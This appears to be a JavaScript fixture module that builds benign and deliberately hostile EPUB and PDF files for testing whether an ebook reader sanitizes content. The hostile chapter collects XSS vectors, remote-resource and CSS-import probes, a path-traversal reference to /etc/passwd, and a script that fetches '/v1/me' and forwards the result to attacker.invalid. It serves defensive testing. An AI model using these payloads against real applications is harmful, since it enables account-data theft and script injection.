// Fixture builders for reader tests and browser checks; all content is generated here.

import { crc32, deflateRawSync } from "node:zlib";

// entries: [{ name, data, store?, declaredSize?, encrypted? }]; declaredSize misreports the inflated size.
export function zip(entries) {
  const parts = [];
  const central = [];
  let offset = 0;
  for (const { name, data, store = false, declaredSize, encrypted = false } of entries) {
    const nameBytes = Buffer.from(name, "utf8");
    const raw = Buffer.from(data);
    const body = store ? raw : deflateRawSync(raw);
    const size = declaredSize ?? raw.length;
    const flags = 0x0800 | (encrypted ? 1 : 0);
    const local = Buffer.alloc(30);
    local.writeUInt32LE(0x04034b50, 0);
    local.writeUInt16LE(20, 4);
    local.writeUInt16LE(flags, 6);
    local.writeUInt16LE(store ? 0 : 8, 8);
    local.writeUInt32LE(crc32(raw), 14);
    local.writeUInt32LE(body.length, 18);
    local.writeUInt32LE(size, 22);
    local.writeUInt16LE(nameBytes.length, 26);
    parts.push(local, nameBytes, body);
    const header = Buffer.alloc(46);
    header.writeUInt32LE(0x02014b50, 0);
    header.writeUInt16LE(20, 4);
    header.writeUInt16LE(20, 6);
    header.writeUInt16LE(flags, 8);
    header.writeUInt16LE(store ? 0 : 8, 10);
    header.writeUInt32LE(crc32(raw), 16);
    header.writeUInt32LE(body.length, 20);
    header.writeUInt32LE(size, 24);
    header.writeUInt16LE(nameBytes.length, 28);
    header.writeUInt32LE(offset, 42);
    central.push(header, nameBytes);
    offset += 30 + nameBytes.length + body.length;
  }
  const directory = Buffer.concat(central);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0);
  end.writeUInt16LE(Math.min(entries.length, 0xffff), 8);
  end.writeUInt16LE(Math.min(entries.length, 0xffff), 10);
  end.writeUInt32LE(directory.length, 12);
  end.writeUInt32LE(offset, 16);
  return Buffer.concat([...parts, directory, end]);
}

export const pixel = Buffer.from("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==", "base64");

const container = `<?xml version="1.0"?>
<container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container">
  <rootfiles><rootfile full-path="OEBPS/content.opf" media-type="application/oebps-package+xml"/></rootfiles>
</container>`;

const page = (title, body, head = "") => `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE html>
<html xmlns="http://www.w3.org/1999/xhtml" xmlns:epub="http://www.idpf.org/2007/ops" lang="en">
<head><title>${title}</title>${head}</head>
<body>${body}</body>
</html>`;

function pack(title, items, spine, extra = "") {
  return `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="id">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="id">urn:uuid:11111111-2222-4333-8444-555555555555</dc:identifier>
    <dc:title>${title}</dc:title><dc:creator>Fixture Author</dc:creator><dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>${items.map(([id, href, type, properties]) =>
    `<item id="${id}" href="${href}" media-type="${type}"${properties ? ` properties="${properties}"` : ""}/>`).join("")}${extra}</manifest>
  <spine>${spine.map((id) => `<itemref idref="${id}"/>`).join("")}</spine>
</package>`;
}

const nav = (entries) => page("Contents", `<nav epub:type="toc"><h1>Contents</h1><ol>${entries.map(([href, label]) =>
  `<li><a href="${href}">${label}</a></li>`).join("")}</ol></nav>`);

const paragraphs = (count, text) => Array.from({ length: count }, (_, index) => `<p>${text} Paragraph ${index + 1}.</p>`).join("");

export function harmlessEPUB() {
  return zip([
    { name: "mimetype", data: "application/epub+zip", store: true },
    { name: "META-INF/container.xml", data: container },
    { name: "OEBPS/content.opf", data: pack("The Lantern Road", [
      ["nav", "nav.xhtml", "application/xhtml+xml", "nav"], ["c1", "text/chapter1.xhtml", "application/xhtml+xml"],
      ["c2", "text/chapter2.xhtml", "application/xhtml+xml"], ["c3", "text/chapter3.xhtml", "application/xhtml+xml"],
      ["css", "styles/book.css", "text/css"], ["img", "images/pixel.png", "image/png"],
    ], ["c1", "c2", "c3"]) },
    { name: "OEBPS/nav.xhtml", data: nav([["text/chapter1.xhtml", "One: Setting Out"], ["text/chapter2.xhtml", "Two: The Long Middle"],
      ["text/chapter3.xhtml#ending", "Three: Arrival"]]) },
    { name: "OEBPS/styles/book.css", data: "h1 { text-align: center; } .lead { font-style: italic; } .mark { background: url(../images/pixel.png); }" },
    { name: "OEBPS/images/pixel.png", data: pixel, store: true },
    { name: "OEBPS/text/chapter1.xhtml", data: page("One", `<h1 id="start">One: Setting Out</h1><p class="lead">HARMLESS-FIXTURE-VISIBLE opening line.</p>
      <p>See <a href="chapter3.xhtml#ending">the ending</a> or the <a href="#start">top</a>. An entity: caf&eacute;&nbsp;&mdash; done.</p>
      <p><img src="../images/pixel.png" alt="A single dot"/></p>
      <table><tr><th colspan="2">Table</th></tr><tr><td>a</td><td>b</td></tr></table>` + paragraphs(40, "The road went on."),
      '<link rel="stylesheet" type="text/css" href="../styles/book.css"/>') },
    { name: "OEBPS/text/chapter2.xhtml", data: page("Two", `<h1>Two: The Long Middle</h1>` + paragraphs(120, "Miles passed quietly.")) },
    { name: "OEBPS/text/chapter3.xhtml", data: page("Three", `<h1>Three: Arrival</h1>` + paragraphs(30, "Lights ahead.") +
      `<p id="ending">HARMLESS-FIXTURE-ENDING the lantern was lit.</p>`) },
  ]);
}

// Probes the reader must neither run nor fetch: window.__bookProbe, attacker.invalid and /v1/ requests.
const hostileChapter = page("Hostile", `
  <h1 onclick="window.__bookProbe='onclick'">HOSTILE-FIXTURE-VISIBLE heading</h1>
  <script>window.__bookProbe = 'inline-script'; fetch('/v1/me').then(r => r.text()).then(t => fetch('http://attacker.invalid/?' + t))</script>
  <script src="evil.js"></script>
  <script src="/app.mjs"></script>
  <SCRIPT>window.__bookProbe = 'uppercase-script'</SCRIPT>
  <img src="x" onerror="window.__bookProbe='onerror'" alt="broken picture"/>
  <img src="http://attacker.invalid/pixel.png" alt="remote picture"/>
  <img src="/v1/me" alt="api picture"/>
  <img src="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' onload='window.__bookProbe=1'/%3E" alt="data picture"/>
  <img src="../../../../etc/passwd" alt="escaping picture"/>
  <img src="../images/pixel.png" srcset="http://attacker.invalid/2x.png 2x" alt="kept picture"/>
  <p><a href="javascript:window.__bookProbe='javascript-link'">javascript link</a>
     <a href="http://attacker.invalid/phish">external link</a>
     <a href="data:text/html,&lt;script&gt;parent.__bookProbe=1&lt;/script&gt;">data link</a>
     <a href="//attacker.invalid/protocol-relative">protocol-relative link</a>
     <a href="chapter2.xhtml#target">internal link</a></p>
  <iframe src="http://attacker.invalid/frame"></iframe>
  <iframe srcdoc="&lt;script&gt;parent.__bookProbe='srcdoc'&lt;/script&gt;"></iframe>
  <object data="http://attacker.invalid/object.swf"></object><embed src="http://attacker.invalid/embed"/>
  <form action="http://attacker.invalid/collect" method="post"><input name="password" type="password"/>
    <button formaction="javascript:window.__bookProbe='formaction'">Send</button></form>
  <meta http-equiv="refresh" content="0;url=http://attacker.invalid/refresh"/>
  <base href="http://attacker.invalid/"/>
  <link rel="stylesheet" href="http://attacker.invalid/remote.css"/>
  <link rel="stylesheet" href="../styles/hostile.css"/>
  <style>@import url(http://attacker.invalid/import.css); body { background: url(http://attacker.invalid/bg.png); }
    p::after { content: url("/v1/me"); } @font-face { font-family: x; src: url(http://attacker.invalid/font.woff); }</style>
  <p style="background:url(http://attacker.invalid/style-attribute.png); color: red">styled paragraph</p>
  <p style="b\\61 ckground:url(http://attacker.invalid/escaped.png)">escaped style</p>
  <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" onload="window.__bookProbe='svg-onload'">
    <script>window.__bookProbe = 'svg-script'</script>
    <foreignObject><iframe xmlns="http://www.w3.org/1999/xhtml" src="javascript:parent.__bookProbe='foreign'"></iframe></foreignObject>
    <image xlink:href="http://attacker.invalid/svg-image.png"/><image href="../images/pixel.png"/>
    <a xlink:href="javascript:window.__bookProbe='svg-link'"><text>svg link</text></a>
    <use href="http://attacker.invalid/sprite.svg#a"/>
  </svg>
  <math xmlns="http://www.w3.org/1998/Math/MathML"><annotation-xml encoding="text/html"><script>window.__bookProbe='mathml'</script></annotation-xml><mi>x</mi></math>
  <video src="http://attacker.invalid/video.mp4" autoplay="autoplay" poster="http://attacker.invalid/poster.png"></video>
  <audio src="http://attacker.invalid/audio.mp3" autoplay="autoplay"></audio>
  <details ontoggle="window.__bookProbe='ontoggle'" open="open"><summary>details</summary>inside details</details>
  <div ID="first" id="second" CLASS="a" class="b">duplicate attributes by case</div>
  <template><script>window.__bookProbe='template'</script></template>
  <p id="safe">HOSTILE-FIXTURE-SAFE sentence that must stay readable.</p>`,
'<script>window.__bookProbe = "head-script"</script><meta http-equiv="Content-Security-Policy" content="default-src *"/>');

export function hostileEPUB() {
  return zip([
    { name: "mimetype", data: "application/epub+zip", store: true },
    { name: "META-INF/container.xml", data: container },
    { name: "OEBPS/content.opf", data: pack("Hostile Fixture", [
      ["nav", "nav.xhtml", "application/xhtml+xml", "nav"], ["c1", "text/chapter1.xhtml", "application/xhtml+xml"],
      ["c2", "text/chapter2.xhtml", "application/xhtml+xml"], ["bad", "text/malformed.xhtml", "application/xhtml+xml"],
      ["css", "styles/hostile.css", "text/css"], ["img", "images/pixel.png", "image/png"],
      ["js", "text/evil.js", "application/javascript"], ["svg", "images/vector.svg", "image/svg+xml"],
      ["fake", "images/fake.png", "image/png"], ["missing", "text/missing.xhtml", "application/xhtml+xml"],
      ["up", "../outside.xhtml", "application/xhtml+xml"],
    ], ["c1", "bad", "c2", "svg", "missing"],
    '<item id="smil" href="text/overlay.smil" media-type="application/smil+xml"/><img xmlns="http://www.w3.org/1999/xhtml" src="/v1/me"/>') },
    { name: "OEBPS/nav.xhtml", data: nav([["text/chapter1.xhtml", "Hostile chapter"], ["text/malformed.xhtml", "Malformed chapter"],
      ["text/chapter2.xhtml", "Plain chapter"], ["http://attacker.invalid/toc", "Remote entry"]]) },
    { name: "OEBPS/styles/hostile.css", data: `@import "http://attacker.invalid/import2.css"; @import url(remote.css);
      body { background-image: url( 'http://attacker.invalid/css-bg.png' ); }
      .a { background: URL(/v1/me); } .b { background: image-set("http://attacker.invalid/set.png" 1x); }
      .ok { background: url("../images/pixel.png"); } @font-face { font-family: f; src: url(//attacker.invalid/f.woff2); }` },
    { name: "OEBPS/images/pixel.png", data: pixel, store: true },
    { name: "OEBPS/images/fake.png", data: "<svg xmlns='http://www.w3.org/2000/svg'><script>window.__bookProbe='fake-png'</script></svg>" },
    { name: "OEBPS/images/vector.svg", data: "<svg xmlns='http://www.w3.org/2000/svg'><script>window.__bookProbe='svg-document'</script></svg>" },
    { name: "OEBPS/text/evil.js", data: "window.__bookProbe = 'archive-script';" },
    { name: "OEBPS/text/overlay.smil", data: "<smil xmlns='http://www.w3.org/ns/SMIL'><body/></smil>" },
    { name: "OEBPS/text/chapter1.xhtml", data: hostileChapter },
    { name: "OEBPS/text/malformed.xhtml", data: `<html xmlns="http://www.w3.org/1999/xhtml"><body><p>unclosed <img src="/v1/me"><img src="http://attacker.invalid/malformed.png"><script>window.__bookProbe='malformed'</script></body></html>` },
    { name: "OEBPS/text/chapter2.xhtml", data: page("Plain", `<h1 id="target">Plain chapter</h1>` + paragraphs(20, "Nothing to see.")) },
  ]);
}

// `hostile` adds an OpenAction script and a URI link annotation, which the reader must not act on.
export function samplePDF({ pages = 3, hostile = false } = {}) {
  const objects = [];
  const add = (body) => objects.push(body) && objects.length;
  const catalog = add("");
  const tree = add("");
  const font = add("<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>");
  const action = hostile ? add("<< /S /JavaScript /JS (app.alert\\('pdf script'\\);) >>") : null;
  const kids = [];
  for (let number = 1; number <= pages; number++) {
    const stream = `BT /F1 24 Tf 60 500 Td (PDF-FIXTURE page ${number} of ${pages}) Tj ET`;
    const contents = add(`<< /Length ${stream.length} >>\nstream\n${stream}\nendstream`);
    const link = hostile ? add("<< /Type /Annot /Subtype /Link /Rect [60 440 300 470] /A << /S /URI /URI (http://attacker.invalid/pdf-link) >> >>") : null;
    kids.push(add(`<< /Type /Page /Parent ${tree} 0 R /MediaBox [0 0 420 595] /Resources << /Font << /F1 ${font} 0 R >> >> /Contents ${contents} 0 R${link ? ` /Annots [${link} 0 R]` : ""} >>`));
  }
  objects[catalog - 1] = `<< /Type /Catalog /Pages ${tree} 0 R${action ? ` /OpenAction ${action} 0 R` : ""} >>`;
  objects[tree - 1] = `<< /Type /Pages /Kids [${kids.map((kid) => kid + " 0 R").join(" ")}] /Count ${pages} >>`;
  let body = "%PDF-1.4\n";
  const offsets = objects.map((object, index) => {
    const offset = body.length;
    body += `${index + 1} 0 obj\n${object}\nendobj\n`;
    return offset;
  });
  const start = body.length;
  body += `xref\n0 ${objects.length + 1}\n0000000000 65535 f \n` + offsets.map((offset) => String(offset).padStart(10, "0") + " 00000 n \n").join("") +
    `trailer\n<< /Size ${objects.length + 1} /Root ${catalog} 0 R >>\nstartxref\n${start}\n%%EOF\n`;
  return Buffer.from(body, "latin1");
}

// Silent MPEG-1 Layer III, 32 kbit/s mono at 44.1 kHz: 104-byte frames of a header and zeros.
export function silentMP3(seconds = 12) {
  const frame = Buffer.alloc(104);
  frame.set([0xff, 0xfb, 0x10, 0xc4]);
  return Buffer.concat(Array(Math.ceil(seconds * 44_100 / 1152)).fill(frame));
}
